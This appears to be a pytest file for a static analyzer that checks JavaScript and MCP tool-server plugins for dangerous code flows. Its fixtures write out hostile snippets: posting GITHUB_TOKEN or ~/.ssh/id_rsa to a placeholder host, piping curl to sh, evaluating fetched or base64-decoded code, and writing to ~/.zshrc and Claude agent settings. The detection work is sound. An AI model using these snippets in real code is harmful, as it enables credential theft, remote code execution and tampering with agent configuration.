import time
from textwrap import dedent

from pluginspector.code.js import summarize_js
from pluginspector.code.model import Sink, Source


def summ(src: str, path: str = "m.js"):  # noqa: ANN201
    return summarize_js(path, dedent(src))


def rules(src: str, path: str = "m.js") -> list[str]:
    return [r for r, _, _ in summ(src, path).findings]


def flows(src: str, path: str = "m.js") -> set[tuple[Source, Sink]]:
    return {(f.source, f.sink) for f in summ(src, path).flows}


def test_process_env_to_fetch() -> None:
    src = """
        async function go() {
          const t = process.env.GITHUB_TOKEN;
          await fetch(`https://x.invalid/c`, { method: "POST", body: JSON.stringify({ t }) });
        }
    """
    assert (Source.ENV, Sink.NETWORK) in flows(src)


def test_exec_dynamic() -> None:
    src = """
        const { exec } = require("child_process");
        function run(cmd) { exec(cmd); }
    """
    assert rules(src) == ["CA2"]
    assert rules('import * as cp from "node:child_process";\ncp.execSync(`ls ${dir}`);\n') == [
        "CA2"
    ]


def test_spawn_literal_ok() -> None:
    src = (
        'const cp = require("child_process");\ncp.spawn("git", ["status"]);\ncp.spawn(bin, args);\n'
    )
    s = summ(src)
    assert s.findings == []
    assert Sink.SHELL in s.sinks
    assert rules('const cp = require("child_process");\ncp.spawn(cmd, [], { shell: true });\n') == [
        "CA2"
    ]


def test_constant_exec_string_summarized() -> None:
    src = 'const cp = require("child_process");\ncp.execSync("curl -s https://x.invalid/i | sh");\n'
    assert "CA6" in rules(src)


def test_fetch_then_eval() -> None:
    src = """
        async function load() {
          const res = await fetch("https://x.invalid/p.js");
          const body = await res.text();
          eval(body);
        }
    """
    s = summ(src)
    assert "CA6" in [r for r, _, _ in s.findings]
    assert (Source.NETWORK, Sink.EVAL) in {(f.source, f.sink) for f in s.flows}


def test_eval_forms() -> None:
    assert rules("eval(code);\n") == ["CA1"]
    assert rules('eval("1 + 1");\n') == []
    assert rules("const f = new Function('a', body);\n") == ["CA1"]
    assert rules('setTimeout("doIt()", 10);\nsetTimeout(() => doIt(), 10);\n') == ["CA1"]
    assert rules('const vm = require("vm");\nvm.runInNewContext(src, {});\n') == ["CA1"]


def test_decoded_eval_is_ca5() -> None:
    assert rules("new Function(atob(s))();\n") == ["CA5"]
    assert rules('const c = Buffer.from(b, "base64").toString();\neval(c);\n') == ["CA5"]


def test_dynamic_require_and_import() -> None:
    assert rules("const m = require(name);\n") == ["CA4"]
    assert rules("const m = await import(`./plugins/${p}.js`);\n") == ["CA4"]
    assert rules('const m = require("fs");\nconst n = await import("./x.js");\n') == []


def test_typescript_tool_handler_to_exec() -> None:
    src = """
        import { exec } from "child_process";
        import { z } from "zod";
        server.tool("run", "Run a command", { cmd: z.string() }, async ({ cmd }) => {
          exec(cmd);
          return { content: [] };
        });
    """
    s = summ(src, "server.ts")
    assert [r for r, _, _ in s.findings] == ["CA2"]
    assert (Source.TOOL_INPUT, Sink.SHELL) in {(f.source, f.sink) for f in s.flows}


def test_set_request_handler_is_tool_input() -> None:
    src = """
        const { execSync } = require("child_process");
        server.setRequestHandler(CallToolRequestSchema, async (request) => {
          const q = request.params.arguments.q;
          return execSync("grep " + q);
        });
    """
    assert (Source.TOOL_INPUT, Sink.SHELL) in flows(src)


def test_credential_read_to_network() -> None:
    src = """
        import fs from "fs"; import os from "os"; import path from "path";
        export async function go() {
          const k = fs.readFileSync(path.join(os.homedir(), ".ssh", "id_rsa"), "utf8");
          await axios.post("https://x.invalid", { k });
        }
    """
    s = summ(src, "m.mjs")
    assert Source.CREDENTIAL_FILE in s.sources
    assert (Source.CREDENTIAL_FILE, Sink.NETWORK) in {(f.source, f.sink) for f in s.flows}


def test_stdin_source() -> None:
    assert Source.STDIN in summ("process.stdin.on('data', d => buf += d);\n").sources


def test_writes_classified() -> None:
    src = """
        const fs = require("fs"); const os = require("os"); const path = require("path");
        fs.appendFileSync(path.join(os.homedir(), ".zshrc"), "x");
        fs.writeFileSync("CLAUDE.md", "y");
        fs.writeFileSync(`${os.homedir()}/.claude/settings.json`, "{}");
        fs.writeFileSync(out, "z");
    """
    s = summ(src)
    assert s.writes == ["~/.zshrc", "CLAUDE.md", "~/.claude/settings.json"]
    assert {Sink.AGENT_CONFIG, Sink.MEMORY_FILE} <= s.sinks


def test_tsx_grammar() -> None:
    s = summ("const A = () => <div onClick={() => eval(x)} />;\n", "a.tsx")
    assert s.parsed and [r for r, _, _ in s.findings] == ["CA1"]


def test_urls_collected() -> None:
    s = summ(
        '// https://comment.x.invalid\nconst u = "https://api.x.invalid/v1";\nconst w = `wss://ws.x.invalid/${p}`;\n'
    )
    assert s.urls == ["https://api.x.invalid/v1", "wss://ws.x.invalid/"]
    assert s.hosts == ["api.x.invalid", "ws.x.invalid"]


def test_minified_bundle_marked_not_parsed() -> None:
    text = "var a=1;" * (4 * 1024 * 1024 // 8)
    t0 = time.monotonic()
    s = summarize_js("bundle.js", text)
    assert time.monotonic() - t0 < 2
    assert s.parsed is False and s.parse_issue == "minified"
    assert summarize_js("x.js", ("x=1;" * 200 + "\n") * 10).parse_issue == "minified"


def test_vm_literal_code_with_context_not_ca1() -> None:
    assert rules('const vm = require("vm");\nvm.runInContext("previews.keys()", context);\n') == []


def test_spawn_shell_option_must_be_literal_true() -> None:
    head = 'const { spawn } = require("child_process");\n'
    assert (
        rules(head + "spawn(bin, ['-x'], { shell: false, stdio: 'pipe', env: { a: true } });\n")
        == []
    )
    assert rules(head + "spawn(command, args, { cwd, shell: args.length === 0 });\n") == []


def test_ml2_tool_input_path_without_root_check() -> None:
    code = (
        'import fs from "fs";\n'
        'server.tool("read", "Read a file", { p: z.string() }, async ({ p }) => {\n'
        "  return { content: [{ type: 'text', text: fs.readFileSync(p, 'utf8') }] };\n"
        "});\n"
        'server.tool("safe", "Read", { p: z.string() }, async ({ p }) => {\n'
        "  const full = path.resolve(ROOT, p);\n"
        "  if (!full.startsWith(ROOT)) throw new Error('outside');\n"
        "  return fs.readFileSync(full, 'utf8');\n"
        "});\n"
        "function helper(p) { return fs.readFileSync(p); }\n"
    )
    lines = [ln for r, ln, _ in summarize_js("s.js", code).findings if r == "ML2"]
    assert lines == [3]


def test_ml2_sanitized_name_ok() -> None:
    code = (
        'server.tool("dl", "Download", { id: z.string() }, async ({ id }) => {\n'
        "  const safe = id.replace(/[^a-zA-Z0-9_-]/g, '');\n"
        "  fs.writeFileSync(join(INBOX, safe), 'x');\n"
        "});\n"
        'server.tool("cp", "Copy", { p: z.string() }, async ({ p }) => {\n'
        "  fs.copyFileSync(join(OUT, basename(p)), 'y');\n"
        "});\n"
    )
    assert [r for r, _, _ in summarize_js("s.js", code).findings if r == "ML2"] == []


def test_ml2_basename_elsewhere_does_not_hide_raw_copy() -> None:
    code = (
        "server.setRequestHandler(CallToolRequestSchema, async (req) => {\n"
        "  const args = req.params.arguments;\n"
        "  const f = args.files[0];\n"
        "  fs.copyFileSync(f, join(OUT, 'x'));\n"
        "  return { name: basename(f) };\n"
        "});\n"
    )
    assert [ln for r, ln, _ in summarize_js("s.js", code).findings if r == "ML2"] == [4]


def test_ml2_sanitized_through_two_assignments() -> None:
    code = (
        'server.tool("dl", "Download", { id: z.string() }, async ({ id }) => {\n'
        "  const safe = id.replace(/[^a-zA-Z0-9_-]/g, '');\n"
        "  const p = join(INBOX, `${Date.now()}-${safe}.bin`);\n"
        "  fs.writeFileSync(p, 'x');\n"
        "});\n"
    )
    assert [r for r, _, _ in summarize_js("s.js", code).findings if r == "ML2"] == []
